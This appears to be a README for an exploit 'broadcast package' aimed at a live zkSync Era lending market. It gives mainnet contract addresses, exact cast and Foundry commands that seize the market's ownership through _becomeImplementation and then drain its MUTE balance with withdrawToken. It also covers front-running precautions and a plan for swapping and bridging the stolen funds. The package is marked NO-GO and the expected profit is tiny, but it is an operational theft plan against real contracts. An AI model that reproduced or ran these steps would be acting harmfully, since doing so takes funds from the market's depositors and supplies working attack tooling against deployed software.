# EX-199 broadcast package — zkFox ProxySmartWallet cToken takeover (zkSync Era, chain 324)

**NO-GO package kept complete/reproducible.** Never sign or broadcast from an untrusted machine; no key is stored in any file. All scripts read `PRIVATE_KEY` / `RPC_URL` from environment only.

## What this does

Two sequential direct EOA transactions against the zfcMUTE market `0xc97299abcbe1e40A75aCd42Bc4e80C0Cbcc95A23`:

1. `_becomeImplementation(bytes)` with `abi.encode(attacker)`. The market falls through to its implementation `0x1836aDe5747a4E7a556Ca60F893A58F176a38E87` (`ProxySmartWallet`). In the delegatecall frame `msg.sender == tx.origin == attacker`, so the hook sets `owner()` in market slot 0 to the attacker.
2. `withdrawToken(MUTE, attacker, 2526190003222138128024)` transfers the market's entire MUTE balance `0x0e97C7a0F8B2C9885C8ac9fC6136e829CbC21d42` to the attacker.

Step 1 must be sent by an EOA directly (no contract wrapper; `msg.sender == tx.origin` is checked). Step 2 must be sent by the same EOA within the same ownership state.

## Files

| File | Purpose |
|---|---|
| `script/Exploit.s.sol` | Foundry script with `vm.startBroadcast(pk)` reading `PRIVATE_KEY` from env; pre-checks chainid 324, implementation and MUTE balance; performs the 2 calls. |
| `preflight.py` | Read-only live preflight: chainid, implementation, owner, MUTE balance, owner-gated control revert, `debug_traceCall` takeover success. No key needed in dry-run. |
| `unsigned_tx.json` | Exact unsigned tx plan (2 calls, calldata, gas limits, fee fields, chainid 324). Replace `0x...beef` with your attacker address when signing manually. |
| `run.sh` | Default `--dry-run`: preflight + print unsigned plan, no signing. `--broadcast` delegates to `submit.sh`. |
| `submit.sh` | Requires `CONFIRM_BROADCAST=YES_BROADCAST_EX-199`, `PRIVATE_KEY`, `RPC_URL`; re-runs preflight then `forge script ... --broadcast`. |
| `foundry.toml` | Build config; out/cache directed to `/tmp` so report folder stays clean. |
| `lib/forge-std/` | Vendored Foundry library (not authored, not listed in verdict files). |

## Env vars (names only)

- `RPC_URL` (zkSync Era RPC; for dry-run defaults to public `https://mainnet.era.zksync.io`)
- `PRIVATE_KEY` (only for broadcast; never echoed/stored)
- `ATTACKER` (optional dry-run address; otherwise derived from key or default `0x...bEEF`)
- `CONFIRM_BROADCAST=YES_BROADCAST_EX-199` (only for broadcast)

## Exact commands

```bash
cd execution-campaign/reports/EX-199-zkfox-proxysmartwallet-ctoken-takeover/broadcast

# Dry-run (default, read-only, no key needed):
bash run.sh --dry-run
# or:
python3 preflight.py

# Guarded broadcast (only if you accept the NO-GO; key from env):
export RPC_URL="https://mainnet.era.zksync.io"   # or your own/private RPC
export PRIVATE_KEY                                 # your EOA key in env; never in a file
export CONFIRM_BROADCAST=YES_BROADCAST_EX-199
bash run.sh --broadcast
```

Equivalent manual commands from `unsigned_tx.json` (using `cast`):

```bash
cast send 0xc97299abcbe1e40A75aCd42Bc4e80C0Cbcc95A23 \
  "_becomeImplementation(bytes)" 0x0000000000000000000000000000000000000000000000000000000000000020... # use exact data in unsigned_tx.json
cast send 0xc97299abcbe1e40A75aCd42Bc4e80C0Cbcc95A23 \
  "withdrawToken(address,address,uint256)" \
  0x0e97C7a0F8B2C9885C8ac9fC6136e829CbC21d42 <ATTACKER> 2526190003222138128024
```

(Use `unsigned_tx.json.transactions[].data` verbatim; the first calldata encodes `abi.encode(attacker)` for the attacker in the last 20 bytes.)

## Preflight / abort conditions

`preflight.py` aborts if any of the following is false at the latest block:

- `eth_chainId == 324`.
- Market `implementation() == 0x1836aDe5747a4E7a556Ca60F893A58F176a38E87`.
- Market MUTE `balanceOf(market) > 0` (expected fresh pin `2,526,190,003,222,138,128,024` raw, block `73512966`; if already 0 abort).
- Unprivileged `withdrawToken` call from the attacker reverts (`Ownable: caller is not the owner`).
- `debug_traceCall` from the EOA with `_becomeImplementation(bytes abi.encode(attacker))` succeeds (tx.origin=from).

Abort broadcast if any check fails or if gas price is unexpected (> 0.1 gwei on zkSync Era); worst-case gas loss is ~$0.007-$0.026.

## Expected output (pinned block 73512966, hash `0x83f708...` timestamp 2026-12-24T19:59:38Z)

- Owner before: `0xa7b5583c01d3fbe1b856c8fb07f9abd36783d060`.
- Market MUTE balance: `2526190003222138128024` raw = `2526.190003222138128024 MUTE`.
- After both txs: attacker receives ~2,526.19 MUTE; market MUTE = 0; market owner = attacker.
- Exit: MuteSwitch **MUTE/WETH** pool `0xb85feb6aF3412d690DFDA280b73EaED73a2315bC` `getAmountOut(2526190003222138128024, MUTE)` at pin = `123,721,277,247,981` wei WETH (~$0.18919 at ETH $1529.20; pairFee=1 = 0.01%). Alternative MUTE/USDC.e pool `0x1bb4855770Eb93e96f5793ABCAcc3106c2Becf31` `getAmountOut` = `188,910` raw USDC.e ($0.18891). Sell MUTE on MuteSwitch router/pool or hold (MUTE is ERC-20 at `0x0e97...`).
- Gas: two txs ~99,898 gas actual trace (`49,492` + `50,406`); zkSync `zks_estimateFee` gas limits `168,970` + `207,952` at `45,250,000 wei` (~$0.0069 actual / $0.0261 limit-bound). Net on target chain ~$0.182 / ~$0.163 before bridge; full ETH treasury repatriation is uneconomic.

## Explorer links

- Market: https://explorer.zksync.io/address/0xc97299abcbe1e40A75aCd42Bc4e80C0Cbcc95A23
- Implementation: https://explorer.zksync.io/address/0x1836aDe5747a4E7a556Ca60F893A58F176a38E87
- MUTE token: https://explorer.zksync.io/address/0x0e97C7a0F8B2C9885C8ac9fC6136e829CbC21d42
- MUTE/WETH pool: https://explorer.zksync.io/address/0xb85feb6aF3412d690DFDA280b73EaED73a2315bC

## Private mempool / ordering / copycat

- zkSync Era has a **single sequencer and no public mempool/txpool RPC** (Chainstack/ZKsync docs: sequencer-only; `txpool_status` not exposed). There is no Flashbots Protect / MEV Blocker bundle support on Era. Submitting directly to the official sequencer RPC (`https://mainnet.era.zksync.io`) or a direct/private RPC provider avoids public peer gossip; sequencer ordering is still trusted.
- Copycat risk: after step 1 lands, anyone can see the new owner is attacker (owner slot) and cannot call `withdrawToken`; no one else can displace owner because `_becomeImplementation` would overwrite owner if called again by another EOA! **Critical:** between tx1 and tx2, another EOA can call `_becomeImplementation(itself)` and take ownership, front-running tx2. Send tx1 and tx2 back-to-back with the same EOA, high enough fee, and verify tx1 owner state before/with tx2; do not expose tx1 alone. If tx1 reverts or another front-runs, worst-case loss is gas only (~$0.003-$0.007).
- Forced-inclusion fallback: zkSync Era L1 priority queue via the L1 diamond proxy (`0x32400084C286CF3E17e7B677ea9583e60a000324`) can force txs but is slow/expensive; not warranted for ~$0.18.

## Rollback / exit plan

- If tx1 succeeds and tx2 fails: you are `owner()` of the market; retry `withdrawToken` (only owner can; no one can lock you out unless they re-call `_becomeImplementation` to take ownership). Retry immediately.
- If tx1 fails (e.g., implementation upgraded by admin): abort; you spent only gas, no principal.
- After MUTE sweep: approve MuteSwitch router/pool and swap MUTE→WETH (or MUTE→USDC.e). Unwrap WETH to ETH; profit must be bridged to Ethereum L1: canonical zkSync bridge withdrawal has ≥24h delay per 2026 ZIP-17 plus L1 claim gas; Across quote for 0.0002 ETH (~$0.30) returns `Sent amount is too low relative to fees`; 0.01 ETH quote requires min 0.000325 ETH and fee 0.0000144 ETH. Best is to leave ETH on zkSync Era / use CEX if already bridging larger treasury. Bridge route details are in `../REPORT.md` §2.
- Do not sweep other markets unless you accept dust-only gain (WETH 2 wei, USDT 3 raw units, USDC 0).
